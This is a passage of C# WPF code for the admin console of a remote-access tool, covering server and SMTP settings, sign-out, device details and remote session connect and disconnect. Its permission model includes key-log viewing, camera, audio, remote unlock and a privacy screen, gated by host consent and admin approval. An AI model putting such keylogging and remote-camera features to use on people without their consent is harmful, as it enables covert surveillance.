            ShowInlineFeedback(ServerSettingsStatusText, "Enter a valid HTTPS server URL.", InlineFeedbackKind.Error);
            return;
        }

        var normalized = uri.GetLeftPart(UriPartial.Authority).TrimEnd('/');
        var cfg = _configStore.Load();
        var previous = cfg.BackendBaseUrl.TrimEnd('/');
        var changed = !string.Equals(previous, normalized, StringComparison.OrdinalIgnoreCase);

        if (!changed)
        {
            ShowInlineFeedback(ServerSettingsStatusText, "No changes were made.", InlineFeedbackKind.NoChange);
            return;
        }

        if (!string.Equals(_lastSuccessfulServerTestUrl, normalized, StringComparison.OrdinalIgnoreCase))
        {
            ShowInlineFeedback(ServerSettingsStatusText, "Use Test Connection for this server before saving.", InlineFeedbackKind.Error);
            return;
        }

        SaveServerSettingsButton.IsEnabled = false;
        SaveServerSettingsButton.Style = (Style)FindResource("PrimaryButtonStyle");
        try
        {
            cfg.BackendBaseUrl = normalized;
            if (string.IsNullOrWhiteSpace(cfg.UpdateManifestUrl)
                || cfg.UpdateManifestUrl.StartsWith(previous + "/", StringComparison.OrdinalIgnoreCase))
                cfg.UpdateManifestUrl = $"{normalized}/api/updates/latest";
            _configStore.Save(cfg);
            BackendUrlBox.Text = normalized;
            ServerUrlSettingsBox.Text = normalized;
            _sessionClient.SetBackendBaseUrl(normalized);

            ShowInlineFeedback(ServerSettingsStatusText, "Server address saved. Reconnecting to the new server...", InlineFeedbackKind.Success);
            if (_sessionClient.IsSignedIn)
                await SignOutProgrammaticallyAsync();
        }
        finally
        {
            SaveServerSettingsButton.IsEnabled = true;
            SaveServerSettingsButton.Style = (Style)FindResource("SecondaryButtonStyle");
        }
    }

    private void TestServerSettingsButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => TestServerSettingsButton_ClickCoreAsync(sender, e), "TestServerSettingsButton_Click");

    private async Task TestServerSettingsButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var raw = ServerUrlSettingsBox.Text.Trim();
        TestServerSettingsButton.IsEnabled = false;
        TestServerSettingsButton.Style = (Style)FindResource("PrimaryButtonStyle");
        ShowInlineFeedback(ServerSettingsStatusText, "Testing server connection...", InlineFeedbackKind.NoChange);
        try
        {
            var diag = await _sessionClient.CheckBackendConnectivityAsync(raw);
            if (Uri.TryCreate(raw, UriKind.Absolute, out var testedUri)
                && testedUri.Scheme == Uri.UriSchemeHttps
                && diag.Reachable)
            {
                _lastSuccessfulServerTestUrl = testedUri.GetLeftPart(UriPartial.Authority).TrimEnd('/');
            }
            else
            {
                _lastSuccessfulServerTestUrl = null;
            }

            ShowInlineFeedback(
                ServerSettingsStatusText,
                $"[{diag.Category}] Reachable={diag.Reachable}, TLS={diag.UsesTls} ? {diag.Message}",
                diag.Reachable ? InlineFeedbackKind.Success : InlineFeedbackKind.Error);
        }
        catch (Exception ex)
        {
            _lastSuccessfulServerTestUrl = null;
            ShowInlineFeedback(ServerSettingsStatusText, UserFriendlyErrorMapper.ToFriendlyMessage(ex), InlineFeedbackKind.Error);
        }
        finally
        {
            TestServerSettingsButton.IsEnabled = true;
            TestServerSettingsButton.Style = (Style)FindResource("SecondaryButtonStyle");
        }
    }

    private void EmailConfigurationBackButton_Click(object sender, RoutedEventArgs e)
    {
        if (!ConfirmDiscardEmailConfiguration())
            return;
        GoBackOr(AdminNavSection.Settings);
    }

    private async Task LoadAdministratorContactAsync()
    {
        var contact = await _sessionClient.GetAdministratorContactAsync();
        if (contact is null)
            return;
        AdministratorContactEmailBox.Text = contact.Email;
        AdministratorContactWhatsAppBox.Text = contact.WhatsAppNumber;
        _administratorContactEmailSnapshot = contact.Email.Trim();
        _administratorContactWhatsAppSnapshot =
            new string((contact.WhatsAppNumber ?? string.Empty).Where(char.IsDigit).ToArray());
    }

    private void SaveAdministratorContactButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SaveAdministratorContactButton_ClickCoreAsync(sender, e), "SaveAdministratorContactButton_Click");

    private async Task SaveAdministratorContactButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (!_sessionClient.SignedInIsPrimaryAdministrator)
        {
            ShowInlineFeedback(AdministratorContactStatusText, "Only the primary administrator can change contact details.", InlineFeedbackKind.Error);
            return;
        }

        var email = AdministratorContactEmailBox.Text.Trim();
        var whatsApp = AdministratorContactWhatsAppBox.Text.Trim();
        AdministratorContactEmailErrorText.Visibility = Visibility.Collapsed;
        AdministratorContactWhatsAppErrorText.Visibility = Visibility.Collapsed;
        var valid = true;
        if (string.IsNullOrWhiteSpace(email) || !PasswordPolicyValidator.IsValidEmailFormat(email))
        {
            AdministratorContactEmailErrorText.Text = "Enter a valid administrator email address.";
            AdministratorContactEmailErrorText.Visibility = Visibility.Visible;
            valid = false;
        }
        var digits = new string(whatsApp.Where(char.IsDigit).ToArray());
        if (digits.Length is > 0 and (< 7 or > 15))
        {
            AdministratorContactWhatsAppErrorText.Text = "Enter a valid WhatsApp number including the country code.";
            AdministratorContactWhatsAppErrorText.Visibility = Visibility.Visible;
            valid = false;
        }
        if (!valid)
            return;
        whatsApp = digits;

        if (string.Equals(email, _administratorContactEmailSnapshot, StringComparison.OrdinalIgnoreCase)
            && string.Equals(whatsApp, _administratorContactWhatsAppSnapshot, StringComparison.Ordinal))
        {
            ShowInlineFeedback(
                AdministratorContactStatusText,
                "No changes to save.",
                InlineFeedbackKind.NoChange);
            return;
        }

        SaveAdministratorContactButton.IsEnabled = false;
        try
        {
            var saved = await _sessionClient.SaveAdministratorContactAsync(
                new LeoAccess.Contracts.Configuration.AdministratorContactDto(email, whatsApp));
            AdministratorContactEmailBox.Text = saved.Email;
            AdministratorContactWhatsAppBox.Text = saved.WhatsAppNumber;
            _administratorContactEmailSnapshot = saved.Email.Trim();
            _administratorContactWhatsAppSnapshot =
                new string((saved.WhatsAppNumber ?? string.Empty).Where(char.IsDigit).ToArray());
            ShowInlineFeedback(AdministratorContactStatusText, "Administrator contact details saved.", InlineFeedbackKind.Success);
            SetActivityStatus("Administrator contact details saved.");
        }
        catch (Exception ex)
        {
            ShowInlineFeedback(
                AdministratorContactStatusText,
                UserFriendlyErrorMapper.ToFriendlyMessage(ex),
                InlineFeedbackKind.Error);
        }
        finally
        {
            SaveAdministratorContactButton.IsEnabled = true;
        }
    }

    private void SettingsEmailConfigurationButton_Click(object sender, RoutedEventArgs e) => NavigateToSection(AdminNavSection.EmailConfiguration);

    private async Task LoadEmailConfigurationAsync()
    {
        try
        {
            var settings = await _adminVm.LoadEmailProviderSettingsAsync();
            EmailSmtpHostBox.Text = settings.Host;
            EmailSmtpPortBox.Text = settings.Port.ToString();
            EmailSmtpUsernameBox.Text = settings.Username;
            EmailSmtpPasswordBox.Clear();
            EmailSmtpFromNameBox.Text = settings.FromName;
            EmailSmtpFromAddressBox.Text = settings.FromAddress;
            EmailSmtpLastUpdatedText.Text = settings.UpdatedAt is DateTimeOffset updated
                ? $"Last updated {DisplayTime.Format(updated)} by {settings.UpdatedByEmail ?? "system"}. Password configured: {settings.HasPassword}."
                : "Using environment configuration (no database override saved yet).";
            foreach (ComboBoxItem item in EmailSmtpSecurityCombo.Items)
            {
                if (string.Equals(item.Tag as string, settings.SecurityMode, StringComparison.OrdinalIgnoreCase))
                    item.IsSelected = true;
            }
            EmailSmtpTestRecipientBox.Text = _sessionClient.SignedInEmail ?? string.Empty;
            EmailSmtpSaveStatusText.Text = string.Empty;
            EmailSmtpTestStatusText.Text = string.Empty;
            _emailConfigSnapshot = BuildEmailConfigSnapshot();
        }
        catch (Exception ex)
        {
            EmailSmtpSaveStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
        }
    }

    private string BuildEmailConfigSnapshot() =>
        string.Join('\u001f',
            EmailSmtpHostBox.Text.Trim(),
            EmailSmtpPortBox.Text.Trim(),
            EmailSmtpUsernameBox.Text.Trim(),
            EmailSmtpPasswordBox.Password,
            (EmailSmtpSecurityCombo.SelectedItem as ComboBoxItem)?.Tag as string ?? string.Empty,
            EmailSmtpFromAddressBox.Text.Trim(),
            EmailSmtpFromNameBox.Text.Trim());

    private bool ConfirmDiscardEmailConfiguration()
    {
        if (_emailConfigSnapshot is null)
            return true;
        if (string.Equals(_emailConfigSnapshot, BuildEmailConfigSnapshot(), StringComparison.Ordinal))
            return true;
        return _confirmationService.Confirm(
            "Discard Email Configuration Changes",
            "You have unsaved Email Configuration changes. Leave this page and discard them?",
            isDestructive: true);
    }

    private void ReloadEmailSmtpSettingsButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(LoadEmailConfigurationAsync, "ReloadEmailSmtpSettingsButton_Click");

    private void SaveEmailSmtpSettingsButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SaveEmailSmtpSettingsButton_ClickCoreAsync(sender, e), "SaveEmailSmtpSettingsButton_Click");

    private async Task SaveEmailSmtpSettingsButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (!int.TryParse(EmailSmtpPortBox.Text.Trim(), out var port) || port is <= 0 or > 65535)
        {
            EmailSmtpSaveStatusText.Text = "SMTP port must be between 1 and 65535.";
            EmailSmtpSaveStatusText.Foreground = (Brush)FindResource("DangerBrush");
            return;
        }

        var securityMode = (EmailSmtpSecurityCombo.SelectedItem as ComboBoxItem)?.Tag as string ?? EmailSecurityModes.StartTls;
        SaveEmailSmtpSettingsButton.IsEnabled = false;
        EmailSmtpSaveStatusText.Text = "Saving encrypted email configuration...";
        try
        {
            var settings = await _adminVm.SaveEmailProviderSettingsAsync(new UpdateEmailProviderSettingsRequestDto(
                EmailSmtpHostBox.Text.Trim(),
                port,
                EmailSmtpUsernameBox.Text.Trim(),
                string.IsNullOrWhiteSpace(EmailSmtpPasswordBox.Password) ? null : EmailSmtpPasswordBox.Password,
                securityMode,
                EmailSmtpFromAddressBox.Text.Trim(),
                EmailSmtpFromNameBox.Text.Trim(),
                TimeoutSeconds: 30));
            EmailSmtpPasswordBox.Clear();
            EmailSmtpSaveStatusText.Text = settings.IsConfigured
                ? "Email configuration saved and active."
                : "Saved, but the provider is not yet fully configured.";
            EmailSmtpSaveStatusText.Foreground = settings.IsConfigured
                ? (Brush)FindResource("SuccessBrush")
                : (Brush)FindResource("WarningTextBrush");
            _emailConfigSnapshot = BuildEmailConfigSnapshot();
        }
        catch (OperationCanceledException)
        {
            EmailSmtpSaveStatusText.Text = "Email configuration update cancelled.";
        }
        catch (Exception ex)
        {
            EmailSmtpSaveStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            EmailSmtpSaveStatusText.Foreground = (Brush)FindResource("DangerBrush");
        }
        finally
        {
            SaveEmailSmtpSettingsButton.IsEnabled = true;
        }
    }

    private void TestEmailSmtpSettingsButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => TestEmailSmtpSettingsButton_ClickCoreAsync(sender, e), "TestEmailSmtpSettingsButton_Click");

    private async Task TestEmailSmtpSettingsButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var recipient = EmailSmtpTestRecipientBox.Text.Trim();
        if (string.IsNullOrWhiteSpace(recipient))
        {
            EmailSmtpTestStatusText.Text = "Enter a recipient email address.";
            return;
        }

        TestEmailSmtpSettingsButton.IsEnabled = false;
        EmailSmtpTestStatusText.Text = "Testing the saved SMTP provider...";
        try
        {
            var result = await _adminVm.TestEmailProviderAsync(recipient);
            EmailSmtpTestStatusText.Text = result.Success
                ? $"Accepted by SMTP for {result.RecipientEmail}. Check the mailbox for the live test message."
                : $"Test failed: {result.ErrorMessage}";
            EmailSmtpTestStatusText.Foreground = result.Success
                ? (Brush)FindResource("SuccessBrush")
                : (Brush)FindResource("DangerBrush");
        }
        catch (Exception ex)
        {
            EmailSmtpTestStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            EmailSmtpTestStatusText.Foreground = (Brush)FindResource("DangerBrush");
        }
        finally
        {
            TestEmailSmtpSettingsButton.IsEnabled = true;
        }
    }

    private void SettingsSignOutButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SettingsSignOutButton_ClickCoreAsync(sender, e), "SettingsSignOutButton_Click");

    private async Task SettingsSignOutButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        await RequestSignOutWithConfirmationAsync();
    }

    internal async Task<bool> RequestSignOutWithConfirmationAsync()
    {
        return await _adminVm.RequestSignOutWithConfirmationAsync(SignOutProgrammaticallyAsync);
    }

    internal async Task SignOutProgrammaticallyAsync()
    {
        var signingOutSessionId = _activeSessionId;
        await StopRemoteControlAsync(sendReleaseAll: true, "Signing out");
        if (signingOutSessionId is Guid signingOutSession)
        {
            try { await _sessionClient.TerminateSessionAsync(signingOutSession).WaitAsync(TimeSpan.FromSeconds(5)); } catch { }
        }
        _activeSessionId = null;
        _adminVm.ActiveRemoteScreenDeviceId = null;
        _remoteControlActive = false;
        _hasRenderedWebRtcFrame = false;
        _lastInputDiag = null;
        _videoRenderer.ClearSession();
        _lastHostCursor = null;
        HideRemoteCursor();
        StopEmailChangePolling();
        LockFilesForSessionEnd();
        _fileProtection.LockAll();
        await _sessionClient.SignOutAsync();
        _adminVm.NotifyAuthChanged();
        PasswordBox.Clear();
        VisiblePasswordBox.Clear();
        ProfileActionStatusText.Text = string.Empty;
        SignInButton.IsEnabled = true;
        NavSignOutButton.IsEnabled = false;
        RefreshAllButton.IsEnabled = false;
                UpdateSessionControlButtons(isConnected: false, DevicePermission.None);
        ResetDiagnosticsHud("Signed out");
        NavigateToSection(AdminNavSection.Overview);
        SyncChromeFromViewModel();
        SetActivityStatus(string.Empty);
    }

    private void RefreshAllButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => RefreshAllButton_ClickCoreAsync(sender, e), "RefreshAllButton_Click");

    private async Task RefreshAllButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var current = _adminVm.CurrentSection;
        ResetPageTransientState(current, clearSelections: false);
        RefreshAllButton.IsEnabled = false;
        try
        {
            var controlConnected = await _sessionClient.ReconnectForRefreshAsync();
            if (!controlConnected && _adminVm.IsDisconnected)
                SetActivityStatus("Internet is available but the Leo Access backend is not reachable yet. Retrying...");
            await _adminVm.RefreshAllAsync(showRefreshNotification: true);
            switch (current)
            {
                case AdminNavSection.Gallery:
                    RefreshFilesHostDropdown();
                    if (KeylogsSectionPanel.Visibility == Visibility.Visible)
                    {
                        await LoadKeylogsAsync();
                        SetActivityStatus("Refreshed key-log records for the active Host.");
                    }
                    else
                    {
                        RefreshGallery();
                        SetActivityStatus("Refreshed gallery files for the active Host.");
                    }
                    break;

                case AdminNavSection.Settings when _adminVm.IsAdmin:
                    await RefreshStorageDashboardAsync(forceRefresh: true);
                    SetActivityStatus("Refreshed server settings and storage.");
                    break;

                case AdminNavSection.EmailNotifications:
                    await RefreshEmailTemplatesAsync();
                    SetActivityStatus("Refreshed email templates and delivery activity.");
                    break;

                case AdminNavSection.EmailConfiguration:
                    await LoadEmailConfigurationAsync();
                    SetActivityStatus("Refreshed email configuration.");
                    break;

                case AdminNavSection.Profile:
                    await LoadAdminFundingAuditAsync();
                    SetActivityStatus("Refreshed profile and funding history.");
                    break;

                case AdminNavSection.LeoAccess:
                    SetActivityStatus("Refreshed the Remote Screen.");
                    break;

                case AdminNavSection.Invitations:
                    SetActivityStatus("Refreshed invitations and connections.");
                    break;

                case AdminNavSection.Devices:
                    SetActivityStatus("Refreshed Host devices and approval requests.");
                    break;

                default:
                    SetActivityStatus("Refreshed the current page.");
                    break;
            }
        }
        finally
        {
            RefreshAllButton.IsEnabled = _sessionClient.IsSignedIn;
            ResetPageTransientState(current, clearSelections: false);
            RestoreSelections();
            // A refresh must not dismiss an update the user has not closed.
            if (_availableBannerVersion is not null && _pendingUpdateManifest is not null)
                ApplicationUpdateBanner.Visibility = Visibility.Visible;
        }
    }

    private void OverviewOnlineDevicesList_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (OverviewConnectButton is not null)
            OverviewConnectButton.IsEnabled = OverviewOnlineDevicesList.SelectedItems.Count == 1;
    }

    private void OverviewOnlineDevicesList_MouseDoubleClick(object sender, MouseButtonEventArgs e)
    {
        if (OverviewOnlineDevicesList.SelectedItems.Count == 1)
            OverviewConnectButton_Click(OverviewConnectButton, new RoutedEventArgs());
    }

    private void OverviewConnectButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => OverviewConnectButton_ClickCoreAsync(sender, e), "OverviewConnectButton_Click");

    private async Task OverviewConnectButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        using var lease = _connectGuard.TryEnter();
        if (lease is null)
            return;

        if (OverviewOnlineDevicesList.SelectedItem is not DeviceDto selected)
        {
            SetActivityStatus("Select an online device in Overview first.");
            return;
        }

        await StartRemoteSessionAsync(selected);
    }

    private void DeviceSearchBox_TextChanged(object sender, TextChangedEventArgs e)
    {
        if (_adminVm is not null)
            _adminVm.DeviceSearchText = DeviceSearchBox.Text;
    }

    private void DeviceFilterChanged(object sender, SelectionChangedEventArgs e)
    {
        if (_adminVm is null)
            return;
        if (DeviceStatusFilterCombo?.SelectedItem is ComboBoxItem st && st.Content is string stText)
            _adminVm.DeviceStatusFilter = stText;
    }

    private void ApplyAccountPresence(bool isOnline, DateTimeOffset? lastOnlineAt)
    {
        AccountPresenceStatusText.Text = isOnline
            ? "Online"
            : (lastOnlineAt.HasValue ? $"Last seen {DisplayTime.Format(lastOnlineAt.Value)}" : "Last seen unknown");
        AccountPresenceStatusText.Foreground = (Brush)FindResource(
            isOnline ? "SuccessBrush" : "MutedTextBrush");
    }

    private bool _suppressDeviceSelectionPrompt;

    private void DevicesList_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (DevicesList.SelectedItem is DeviceDto selected)
        {
            if (!_suppressDeviceSelectionPrompt
                && _hostEditorDeviceId is Guid previousId
                && previousId != selected.Id
                && HostPermissionEditor.HasTarget
                && HostPermissionEditor.HasUnsavedChanges)
            {
                var previousName = _adminVm.AllDevices.FirstOrDefault(d => d.Id == previousId)?.DisplayName
                    ?? "the previous Host";
                var discard = _confirmationService.Confirm(
                    "Unsaved Permission Changes",
                    $"Permission changes for '{previousName}' have not been saved.\n\n" +
                    "Click OK to discard them and switch Hosts, or Cancel to keep editing.",
                    isDestructive: true);
                if (!discard)
                {
                    var previous = DevicesList.Items.OfType<DeviceDto>()
                        .FirstOrDefault(d => d.Id == previousId);
                    _suppressDeviceSelectionPrompt = true;
                    try
                    {
                        DevicesList.SelectedItem = previous;
                    }
                    finally
                    {
                        _suppressDeviceSelectionPrompt = false;
                    }
                    return;
                }
            }

            _selectedDeviceId = selected.Id;
            _selectedDeviceIndex = DevicesList.SelectedIndex;
        }
        // Keep the last selected id when a live refresh temporarily replaces the DataGrid items;
        // RestoreDeviceSelection re-selects it after the refreshed collection is applied.
        RefreshSelectedDeviceDetails();
    }

    private void RestoreDeviceSelection()
    {
        if (_selectedDeviceId is not Guid id)
            return;

        if (DevicesList.SelectedItem is DeviceDto current && current.Id == id)
        {
            RefreshSelectedDeviceDetails();
            return;
        }

        var restored = DevicesList.Items
            .OfType<DeviceDto>()
            .FirstOrDefault(device => device.Id == id);
        if (restored is not null)
        {
            DevicesList.SelectedItem = restored;
        }
        else
        {
            // The previous row was filtered/deleted. Clear cleanly instead of jumping
            // to an unrelated neighbour and loading its details.
            _selectedDeviceId = null;
            _selectedDeviceIndex = -1;
            DevicesList.SelectedItem = null;
            UpdateHostConnectionButton(null);
        }
    }

    private void RefreshSelectedDeviceDetails()
    {
        if (DevicesList.SelectedItem is not DeviceDto selected)
        {
            SelectedDeviceDetailsText.Text = "Select a device to inspect identity, last-seen status, permissions, and lifecycle actions.";
            HostDetailsScroll.Visibility = Visibility.Collapsed;
            HostDetailsEmptyHint.Visibility = Visibility.Visible;
            ApproveSelectedHostButton.Visibility = Visibility.Collapsed;
            RejectSelectedHostButton.Visibility = Visibility.Collapsed;
            LoadHostPermissionEditor(null);
            HostFilesGalleryButton.IsEnabled = false;
            HostFilesKeylogsButton.IsEnabled = false;
            IssueReEnrolButton.IsEnabled = false;
            UpdateHostConnectionButton(null);
            return;
        }

        // Presence polling replaces DTO instances, so always read the freshest copy by id.
        var d = _adminVm.FilteredDevices.FirstOrDefault(x => x.Id == selected.Id)
            ?? _adminVm.AllDevices.FirstOrDefault(x => x.Id == selected.Id)
            ?? selected;

        SelectedDeviceDetailsText.Text =
            $"Display Name      : {d.DisplayName}\n" +
            $"Device ID         : {d.Id}\n" +
            $"State             : {d.ConciseStateDisplay} (Approved={d.IsApproved}, Revoked={d.IsRevoked})\n" +
            $"User Activity     : {d.ActivityDisplay} (updated {DisplayTime.FormatOr(d.ActivityUpdatedAt, "never")})\n" +
            $"Public IP         : {d.ObservedPublicIp ?? "(unavailable)"}\n" +
            $"Operating System  : {d.OperatingSystem} (App v{d.AppVersion})\n" +
            $"Registered        : {DisplayTime.Format(d.RegisteredAt)}\n" +
            $"Last Connected    : {DisplayTime.FormatOr(d.LastConnectedAt)}\n" +
            $"Last Disconnected : {DisplayTime.FormatOr(d.LastDisconnectedAt)}\n" +
            $"Last Seen         : {d.LastSeenColumnDisplay}\n" +
            $"Fingerprint       : {d.PublicKeyFingerprint}";

        var pendingApproval = !d.IsApproved && !d.IsRevoked;
        HostDetailsScroll.Visibility = Visibility.Visible;
        HostDetailsEmptyHint.Visibility = Visibility.Collapsed;
        ApproveSelectedHostButton.Visibility = pendingApproval && _adminVm.IsAdmin ? Visibility.Visible : Visibility.Collapsed;
        RejectSelectedHostButton.Visibility = pendingApproval && _adminVm.IsAdmin ? Visibility.Visible : Visibility.Collapsed;
        HostLifecycleActionsPanel.Visibility = pendingApproval ? Visibility.Collapsed : Visibility.Visible;
        HostApprovedActionsPanel.Visibility = pendingApproval ? Visibility.Collapsed : Visibility.Visible;
        IssueReEnrolButton.IsEnabled = d.IsApproved && !d.IsRevoked && HasCapability(d, DevicePermission.RemoteUnlock);
        // Refresh the saved grant whenever the user has no unsaved edits. This keeps the
        // camera/audio toggles aligned with the server after live permission updates.
        LoadHostPermissionEditor(d, force: !HostPermissionEditor.HasUnsavedChanges);
        HostFilesGalleryButton.IsEnabled = d.IsApproved && !d.IsRevoked;
        HostFilesKeylogsButton.IsEnabled = d.IsApproved && !d.IsRevoked
            && d.EffectivePermissions.HasFlag(DevicePermission.KeylogAccess);
        UpdateHostConnectionButton(d);
    }

    private static bool HasCapability(DeviceDto device, DevicePermission permission) =>
        device.ConsentedPermissions.HasFlag(permission);

    private static string DescribeCapabilities(DevicePermission permissions)
    {
        var names = new List<string>();
        if (permissions.HasFlag(DevicePermission.ViewScreen)) names.Add("Screen");
        if (permissions.HasFlag(DevicePermission.ControlMouse)) names.Add("Mouse");
        if (permissions.HasFlag(DevicePermission.ControlKeyboard)) names.Add("Keyboard");
        if (permissions.HasFlag(DevicePermission.AudioAccess)) names.Add("Audio");
        if (permissions.HasFlag(DevicePermission.ClipboardAccess)) names.Add("Clipboard");
        if (permissions.HasFlag(DevicePermission.FileTransfer)) names.Add("Files");
        if (permissions.HasFlag(DevicePermission.CameraAccess)) names.Add("Camera");
        if (permissions.HasFlag(DevicePermission.KeylogAccess)) names.Add("Keylog");
        if (permissions.HasFlag(DevicePermission.RemoteUnlock)) names.Add("Unlock");
        if (permissions.HasFlag(DevicePermission.ApplicationLaunch)) names.Add("Launch");
        if (permissions.HasFlag(DevicePermission.WakeOnLan)) names.Add("WOL");
        return names.Count == 0 ? "None" : string.Join(", ", names);
    }

    private void HostConnectionButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => HostConnectionButton_ClickCoreAsync(sender, e), "HostConnectionButton_Click");

    private async Task HostConnectionButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (DevicesList.SelectedItem is not DeviceDto device)
        {
            SetActivityStatus("Select a computer first.");
            return;
        }

        if (_activeSessionId is not null && _activeRemoteHost?.Id == device.Id)
        {
            await DisconnectActiveSessionAsync();
            return;
        }

        if (_activeSessionId is not null)
        {
            SetActivityStatus("Disconnect the active Host before connecting another computer.");
            return;
        }

        if (_hostConnectionBusy)
            return;

        _hostConnectionBusy = true;
        UpdateHostConnectionButton(device);
        try
        {
            await StartRemoteSessionAsync(device);
        }
        finally
        {
            _hostConnectionBusy = false;
            UpdateHostConnectionButton(DevicesList.SelectedItem as DeviceDto);
        }
    }

    private void UpdateHostConnectionButton(DeviceDto? device)
    {
        // The Host detail panel no longer carries a second Connect control; the
        // Remote Screen host selector is the single connection surface.
        _ = device;
        UpdateTestComputerButtonsUi();
    }

    private async Task<bool> WaitForRemoteConnectionAsync(Guid sessionId, TimeSpan timeout)
    {
        var startedUtc = DateTimeOffset.UtcNow;
        var deadline = startedUtc + timeout;
        // A locked Host sits on the Windows secure desktop and cannot capture frames.
        // Keep the session alive long enough for the owner to unlock it instead of
        // failing with the generic "no live screen" error after 20 seconds.
        var lockedDeadline = startedUtc + TimeSpan.FromSeconds(90);
        var sawLockedHost = false;
        while (DateTimeOffset.UtcNow < lockedDeadline)
        {
            if (_activeSessionId != sessionId)
                return false;
            if (_hasRenderedWebRtcFrame)
                return true;

            // A rendered Host preview frame is a live screen too. This keeps the session
            // alive when the realtime WebRTC lane is still establishing or stalled.
            if (_lastRenderedFrameUtc != DateTime.MinValue
                && DateTime.UtcNow - _lastRenderedFrameUtc < TimeSpan.FromSeconds(3))
                return true;

            try
            {
                if (_sessionClient.ActiveWebRtcSession is { EndToEndMediaVerified: true })
                    return true;
            }
            catch
            {
                // Media diagnostics can be transient during ICE establishment.
            }

            if (_hostLockedDuringConnect)
            {
                sawLockedHost = true;
                UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(
                    FriendlyConnectionState.WaitingForWindowsUnlock,
                    _activeHostDisplayName,
                    string.IsNullOrWhiteSpace(_hostLockedDetail) ? null : _hostLockedDetail));
            }
            else
            {
                if (sawLockedHost)
                {
                    // Capture resumes as soon as the Host is unlocked; allow a short
                    // grace period for the first frame before giving up.
                    sawLockedHost = false;
                    deadline = DateTimeOffset.UtcNow + TimeSpan.FromSeconds(15);
                }

                if (DateTimeOffset.UtcNow >= deadline)
                    return false;
            }

            await Task.Delay(150);
        }

        return false;
    }

    private async Task DisconnectActiveSessionAsync()
    {
        if (_activeSessionId is not Guid sid)
            return;

        var hostName = string.IsNullOrWhiteSpace(_activeHostDisplayName) ? "the remote Host" : _activeHostDisplayName;
        if (!_confirmationService.Confirm(
                "Disconnect Remote Session",
                $"End the remote session with {hostName}? The Host session and remote control will be released.",
                isDestructive: true))
        {
            return;
        }

        _hostConnectionBusy = true;
        UpdateHostConnectionButton(DevicesList?.SelectedItem as DeviceDto);
        try
        {
            if (_loopbackSession)
                EmergencyReleaseSignal.Trigger();

            // Tear down every media surface tied to this session before the session ends.
            var camera = _activeCameraWindow;
            _activeCameraWindow = null;
            UpdateCameraButtonState();
            if (camera is not null)
            {
                try { camera.Close(); } catch { }
                if (camera.CloseCleanupTask is { } cleanup)
                {
                    try { await cleanup.WaitAsync(TimeSpan.FromSeconds(4)); } catch { }
                }
            }
            try
            {
                if (_sessionClient.RemoteMicrophoneEnabled)
                    await _sessionClient.SetRemoteMicrophoneEnabledAsync(false);
            }
            catch { }
            _remoteAudioEnabled = false;
            try { await _sessionClient.SetRemoteAudioEnabledAsync(sid, false, false); } catch { }

            _remoteFullScreenWindow?.Close();
            _remoteFullScreenWindow = null;
            _remoteFloatingWindow?.Close();
            _remoteFloatingWindow = null;

            await StopRemoteControlAsync(sendReleaseAll: true, "Session disconnecting", releasePrivacy: true);
            _shortcutMonitor?.SetEnabled(false);
            _loopbackSession = false;
            _activeSessionId = null;
            _adminVm.ActiveRemoteScreenDeviceId = null;
            _hasRenderedWebRtcFrame = false;
            _lastInputDiag = null;
            _lastCaptureDiag = null;
            _videoRenderer.ClearSession();
            _lastHostCursor = null;
            HideRemoteCursor();
            _privacyScreenEnabled = false;
            SetHostLockedUi(false);
            _controlMode = _preferredControlMode;
            SetControlModeSelection(_controlMode);
            SetPrivacySelection(false);
            UpdateSessionControlButtons(isConnected: false, DevicePermission.None);
            await _sessionClient.TerminateSessionAsync(sid);
            UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(FriendlyConnectionState.Idle));
            ResetDiagnosticsHud("Disconnected");
            SetActivityStatus("Remote session ended.");
        }
        catch (Exception ex)
        {
            SetActivityStatus($"Disconnect failed: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}");
        }
        finally
        {
            _hostConnectionBusy = false;
            LockFilesForSessionEnd();
            UpdateHostConnectionButton(DevicesList?.SelectedItem as DeviceDto);
        }
    }

    private void RenameHostPanelButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => RenameHostPanelButton_ClickCoreAsync(sender, e), "RenameHostPanelButton_Click");

    private async Task RenameHostPanelButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (DevicesList.SelectedItem is not DeviceDto device)
        {
            SetActivityStatus("Select a computer first.");
            return;
        }
        var prompt = new TextPromptDialog(
            "Rename Host",
            "Choose a clear name for this Windows computer.",
            "Computer name",
            defaultValue: device.DisplayName)
        {
            Owner = this
        };
        if (prompt.ShowDialog() != true)
            return;
        try
        {
            await _adminVm.RenameDeviceAsync(device.Id, prompt.Value);
            await _adminVm.RefreshAllAsync();
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void DeleteHostPanelButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => DeleteHostPanelButton_ClickCoreAsync(sender, e), "DeleteHostPanelButton_Click");

